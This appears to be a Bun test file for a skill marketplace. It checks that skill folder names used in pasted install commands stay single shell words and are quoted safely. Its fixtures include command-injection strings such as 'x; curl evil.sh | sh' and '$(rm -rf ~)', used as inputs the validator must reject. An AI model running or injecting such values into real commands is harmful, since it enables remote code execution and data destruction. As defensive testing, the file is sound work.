import { describe, expect, it } from "bun:test";
import { bundleProblem } from "./bundle";
import { isSkillName, shellQuote, skillInstallSteps, skillNameFromPaths } from "./skill-install";

// A skill's folder name is chosen by whoever listed it and ends up in commands
// a buyer pastes into a terminal. These are the checks that keep it one word.

const HOSTILE = [
  "x; curl evil.sh | sh",
  "$(rm -rf ~)",
  "`id`",
  "a b",
  "it's",
  "-rf",
  ".hidden",
  "..",
  "name\nrm -rf /",
];

describe("skill folder names", () => {
  it("accepts the names real skills use", () => {
    for (const name of ["deploy-contract", "audit_v2", "Skill.Name-1", "x"]) {
      expect(`${name}: ${isSkillName(name)}`).toBe(`${name}: true`);
    }
  });

  it("refuses anything a shell would read as more than a word", () => {
    for (const name of HOSTILE) {
      expect(`${name}: ${isSkillName(name)}`).toBe(`${name}: false`);
    }
  });

  it("are checked when a listing is uploaded", () => {
    expect(bundleProblem({ "deploy-contract/SKILL.md": "# x" })).toBeNull();
    expect(bundleProblem({ "x; curl evil.sh | sh/SKILL.md": "# x" })).toContain("skill folder");
    expect(bundleProblem({ "$(id)/SKILL.md": "# x" })).toContain("skill folder");
    // Other paths keep the rules they had: this is about the one that is read
    // out as a shell argument.
    expect(bundleProblem({ "good/SKILL.md": "# x", "good/notes with spaces.md": "y" })).toBeNull();
  });

  it("are refused when read back from paths nobody checked", () => {
    // Listing metadata comes from the chain, not through bundleProblem.
    expect(skillNameFromPaths(["deploy/SKILL.md", "deploy/a.md"])).toBe("deploy");
    for (const name of HOSTILE) {
      expect(skillNameFromPaths([`${name}/SKILL.md`])).toBeNull();
    }
    expect(skillNameFromPaths(["SKILL.md"])).toBeNull();
  });
});

describe("the install commands", () => {
  it("read as typed for an ordinary name", () => {
    const [save] = skillInstallSteps("deploy-contract");
    expect(save.code).toContain("mkdir -p .devstation/skills/deploy-contract\n");
  });

  it("keep any name to a single shell word", () => {
    const [save] = skillInstallSteps("x'; curl evil.sh | sh; echo '");
    const first = save.code!.split("\n")[0];
    expect(first).toBe(`mkdir -p '.devstation/skills/x'\\''; curl evil.sh | sh; echo '\\'''`);
  });

  it("quotes with the close-escape-reopen idiom", () => {
    expect(shellQuote("plain/path-1.md")).toBe("plain/path-1.md");
    expect(shellQuote("a b")).toBe("'a b'");
    expect(shellQuote("it's")).toBe(`'it'\\''s'`);
  });
});
